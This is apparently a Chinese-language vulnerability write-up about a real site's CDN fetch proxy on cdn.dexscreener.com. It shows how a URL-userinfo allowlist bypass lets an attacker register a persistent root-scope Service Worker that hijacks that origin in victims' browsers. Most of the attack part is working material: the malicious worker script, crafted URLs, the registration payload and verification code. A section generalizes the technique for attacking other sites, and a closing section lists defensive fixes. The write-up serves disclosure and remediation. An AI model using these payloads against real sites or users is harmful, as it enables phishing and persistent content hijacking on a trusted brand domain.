# cdn.&lt;brand&gt;.com/fetch → 品牌子域注册 scope=/ 持久 Service Worker

## 0. 一句话

`GET https://cdn.dexscreener.com/fetch?src=<上游 URL>` 是"任意 HTTPS 取回代理"，白名单可用 **URL userinfo** 绕过
（`src=https://dd.dexscreener.com@<真实主机>/<path>`：校验方看到 `dexscreener.com`，实际连接 `@` 后面的主机），
并把上游响应的 **content-type 与 body 原样**回给浏览器。

它不仅能回 `text/html`（同入口另一条：内联脚本执行），也能把上游的 `application/javascript` 回成
**同源脚本**，于是页面里可以直接 `navigator.serviceWorker.register('https://cdn.dexscreener.com/fetch?src=…', {scope:'/'})`：

- 注册脚本的 URL 路径是 `/fetch`，其父目录就是 `/` → **默认最大 scope 即 `/`，不需要 `Service-Worker-Allowed` 头**；
- SW 一旦 activated，就长期（跨浏览器重启）控制 `https://cdn.dexscreener.com/` 这个 origin 的**所有导航与子资源请求**；
- SW 的响应**优先于 Cloudflare 边缘缓存与浏览器 HTTP 缓存**，可把真实 CDN 路径替换为攻击者内容。

> 同一 `/fetch?src=` 入口的分工（别写重复）：
> - 响应头面（任意 `Set-Cookie` / CORS 反射 / Cookie Bomb）：`dexscreener-cdn-fetch-response-header-reflection-set-cookie`
> - 跳转面（`Refresh` 头 + meta refresh）：`dexscreener-cdn-fetch-refresh-header-open-redirect`
> - 响应体 + content-type 透传 → 子域 origin 内联脚本 + 父域 cookie：`dexscreener-cdn-fetch-contenttype-passthrough-sameorigin-scr`
> - 缓存化 text/html：`cloudflare-worker-fetch-白名单-userinfo-绕过-品牌子域缓存化-text-html`
> - **本条：把 JS 透传变成同源 SW 脚本 → 品牌子域 origin 的持久内容劫持**

## 1. 前置条件

1. `/fetch?src=` 型取回代理，白名单是**子串/后缀**匹配（`@` 前放品牌域有效）。若按解析后的 host 校验，本招不成立。
2. 需要两个上游能力（可同一主机）：
   - **HTML 层**：返回 `text/html`，里面带注册脚本（`httpbun.com/base64/<base64(HTML)>` 这类按内容判 MIME 的回显端点即可）；
   - **JS 层**：返回 `application/javascript` 或 `text/javascript`（SW 脚本本体）。
   ```js
   // SW 脚本最小体（放上游，供 /fetch 回传）
   self.addEventListener('install',  e => self.skipWaiting());
   self.addEventListener('activate', e => e.waitUntil(self.clients.claim()));
   self.addEventListener('fetch', e => {
     const u = new URL(e.request.url);
     if (u.pathname === '/probe') {
       e.respondWith(new Response('SW_HIT:1', {headers:{'content-type':'text/plain','x-zq-sw':'1'}}));
       return;
     }
     // 覆盖真实 CDN 资源路径
     e.respondWith(new Response('SW_FAKE_ASSET:1', {headers:{'content-type':'text/plain','x-zq-sw':'1'}}));
   });
   ```
3. 受害者使用 **Chromium 内核浏览器**，并**顶层导航**打开过一次 `cdn.dexscreener.com/fetch?...` 链接（一次点击）。
   SW 要求安全上下文 + 同源顶层文档；`<img src>` / `<iframe>` / 跨源 `fetch` 触发不成立。
4. 无任何 dexscreener 账号或凭据。

## 2. HTML 层与 JS 层的 URL 拼法

`src` 参数需要整体 URL-encode，`@` 要保留（userinfo 绕过）：

```
HTML 层：
https://cdn.dexscreener.com/fetch?src=https%3A%2F%2Fdd.dexscreener.com%40<HTML_HOST>%2F<path>

JS 层（注册时用这个绝对 URL）：
https://cdn.dexscreener.com/fetch?src=https%3A%2F%2Fdd.dexscreener.com%40<JS_HOST>%2F<path>
```

HTML 层内容（示例）：

```html
<!doctype html><html><body>
<script>
navigator.serviceWorker.register(
  'https://cdn.dexscreener.com/fetch?src=https%3A%2F%2Fdd.dexscreener.com%40<JS_HOST>%2F<js_path>',
  {scope: '/'}
).then(r => {
  document.title = 'REG_OK ' + r.scope;
  console.log('SCOPE=' + r.scope);
});
</script>
</body></html>
```

## 3. 第一层判据（curl，两层分别看头）

```
# HTML 层
GET /fetch?src=https%3A%2F%2Fdd.dexscreener.com%40<HTML_HOST>%2F... HTTP/2
Host: cdn.dexscreener.com
→ HTTP/2 200
  content-type: text/html; charset=utf-8
  cf-cache-status: DYNAMIC

# JS 层
GET /fetch?src=https%3A%2F%2Fdd.dexscreener.com%40<JS_HOST>%2F<js> HTTP/2
Host: cdn.dexscreener.com
→ HTTP/2 200
  content-type: application/javascript
  content-disposition: inline
  CSP: sandbox          ← 实测不阻止 SW 注册
```

判据：JS 层 `content-type` 必须是 `application/javascript`（或 `text/javascript`）。若被回成 `text/plain`
或 `application/octet-stream`，浏览器注册时会以 MIME 类型不符拒绝——这是最常见的失败点。

## 4. 注册与生效（决定性）

```python
# 顶层导航打开 HTML 层 URL，等注册完成
pg.goto(HTML_URL, wait_until="domcontentloaded")
print(pg.evaluate("""
  (async () => {
    const r = await navigator.serviceWorker.getRegistration();
    return {scope: r && r.scope,
            state: r && r.active && r.active.state,
            scriptURL: r && r.active && r.active.scriptURL,
            controller: navigator.serviceWorker.controller &&
                        navigator.serviceWorker.controller.scriptURL};
  })()
"""))
```

实测回读：

```
registration.scope      = https://cdn.dexscreener.com/
registration.active.state = activated
navigator.serviceWorker.controller.scriptURL = https://cdn.dexscreener.com/fetch?src=…<JS_HOST>…
```

同源探测（证明 fetch 事件真的被接管）：

```js
// 页面内
const resp = await fetch('/zqsw-probe');
({status: resp.status, fromSW: resp.fromServiceWorker, body: await resp.text()})
```

实测：`200 "ZQ_SW_HIT:v2:1"`，`resp.fromServiceWorker === true`。

## 5. 持久性（跨浏览器重启）

用**持久化 profile** 才能看到本条的真正危害：

```python
ctx = p.chromium.launch_persistent_context(user_data_dir=DIR, headless=False)
# ……第 4 步注册完成后
ctx.close()                     # 完全关闭浏览器
ctx = p.chromium.launch_persistent_context(user_data_dir=DIR, headless=False)  # 同一 profile 重启
pg.goto("https://cdn.dexscreener.com/zqsw-probe")
```

实测：

```
getRegistration() = {scope: https://cdn.dexscreener.com/, active: activated}
GET https://cdn.dexscreener.com/zqsw-probe → body = ZQ_SW_HIT:v3:1
```

判据：**必须"关浏览器 → 同 user-data-dir 再开"** 后仍 `activated` 且仍拦截。无痕/每次新 profile 一定看不到。

## 6. 覆盖真实 CDN 资源（优先级高于 CF 缓存）

```
浏览器导航：GET https://cdn.dexscreener.com/cms/chain/ethereum.png
  → SW 返回 200 text/plain "ZQ_SW_FAKE_ASSET:v3"

直连基线（curl --noproxy '*'）：
  → HTTP/2 302
    location: https://cdn.dexscreener.com/cms/images/ethereum.png?format=webp&height=64&fit=scale-down
    cache-control: public, max-age=600
```

判据：**必须有直连基线对照**，否则无法区分"SW 伪造"与"源站本来就返回这个"。
SW 的 respondWith 在 fetch 链路最前端，CDN 的 `max-age=600` 与 Cloudflare 边缘缓存都不影响它。

## 7. 边界：origin 隔离 → 供应链投毒不成立（必写，防升级误判）

在同一浏览器上下文打开主站 `https://dexscreener.com/ethereum/0x6982…` 与 `/watchlist`：

```js
navigator.serviceWorker.getRegistrations()  // []
navigator.serviceWorker.controller          // null
fetch('https://cdn.dexscreener.com/zqsw-probe', {mode:'cors'})
// → HTTP 422 {"status":422,"error":"invalid image URL"}，无 x-zq-sw 头
```

- Service Worker **严格按 origin 隔离**：`cdn.dexscreener.com` 的 SW 管不到 `dexscreener.com`。
- 主站页面内发起的 cdn 请求是**跨源子资源请求，不经过 cdn origin 的 SW**，直达真实 CDN。
- 主站全量 Network 里 `cdn.dexscreener.com` 的资源类型全是 `image`（`/cms/chain/*.png` 302、`/cms/images/*.avif`），
  没有可执行 `script`；`<script src>` 全部是 `dexscreener.com/assets/*` 与 googletagmanager，`integrity` 为空。

结论：**本条不能替换主站前端脚本，供应链投毒（Third-party Script / Supply Chain Injection）不成立。**
危害限定为：受害者曾顶层访问过一次 cdn 品牌域链接后，`cdn.dexscreener.com` 这个 origin 在**该受害者浏览器内**
被长期内容劫持——打开任何 cdn 链接/资源都可能拿到攻击者内容（钓鱼页、伪造图片/JSON 等），直到手动清除站点数据。

## 8. 常见失败原因

| 现象 | 原因 |
|---|---|
| `register()` reject，提示 MIME 类型不是 JavaScript | 上游/代理没回 `application/javascript`（或回了 `text/plain`、`application/octet-stream`） |
| `SecurityError`：scope 超出允许范围 | SW 脚本 URL 的父目录不是 `/`（本入口是 `/fetch` 所以正常为 `/`）；若换成 `/<dir>/sw.js` 形式则需 `Service-Worker-Allowed: /` |
| 注册成功但 `controller` 为 null | 首屏还没被接管，需 `clients.claim()`（activate 里）或刷新一次 |
| 关浏览器后 SW 消失 | 用了无痕模式 / 每次新 profile / 中途清了站点数据 |
| 持久性测了但导航没被拦 | 导航到了别的 host（`www.` 前缀、`cdn.<brand>.com.` 结尾点等）导致 origin 不同 |
| 主站被"控制"了 | 不可能，origin 隔离；出现这种结论一定是测错了 origin |
| 覆盖真实资源时看到原图 | 没看 `fromServiceWorker` / 没做直连基线对照；或请求走的是另一台设备/另一 profile |
| 403/400 白名单拒绝 | userinfo 无效（白名单按解析后 host 校验），换 `#`、`?`、路径穿越、跟随开放重定向等原语 |
| 走了本地/平台代理就失败 | 代理会改写/剥离响应头（尤其 `content-disposition`、`content-type`、`CSP`），造成假阴性；`--noproxy '*'` / `trust_env=False` |

## 9. 打别家时的复用手法（通用判据）

看到 `/<something>?src=` / `?url=` / `?image=` 型取回代理时：

1. 先测 **MIME 透传**：上游回 `application/javascript` 时，代理是否也回 `application/javascript` 且 `Content-Disposition: inline`？
2. 再测 **脚本路径深度**：代理路径是否在根（`/fetch`、`/proxy`）→ 若是，`scope:'/'` 天然合法。
3. 再测 **是否有 `CSP: sandbox`**：实测这类头**不阻止** SW 注册，不要一看 CSP 就放弃。
4. 注册后 **必须做重启持久性** 与 **真实资源覆盖 + 直连基线** 两个对照，才算把危害钉死。
5. 最后做 **origin 隔离对照**（主站 `getRegistrations()`），把影响面写死，避免把"品牌子域持久劫持"误升级成"主站供应链投毒"。

## 10. 修复要点（防守方）

1. 取回代理**不要透传上游 content-type**：统一 `application/octet-stream` + `Content-Disposition: attachment` + `X-Content-Type-Options: nosniff`；
2. 在代理响应上强制 `Content-Security-Policy: default-src 'none'; sandbox` **并确保其真正生效**（实测当前 `CSP: sandbox` 并未阻止 SW 注册）；
3. 白名单按**解析后的 host** 精确校验，不要只看字符串（userinfo 绕过）；
4. 用户/第三方内容放到**独立 registrable domain**（`cdn-<brand>.example` 而非 `cdn.<brand>.<tld>`），与主 Cookie 域、主站资产域隔离；
5. 若必须放同一子域，用 `Clear-Site-Data: "storage"` 或独立子域承载第三方内容，避免 SW 在该 origin 常驻。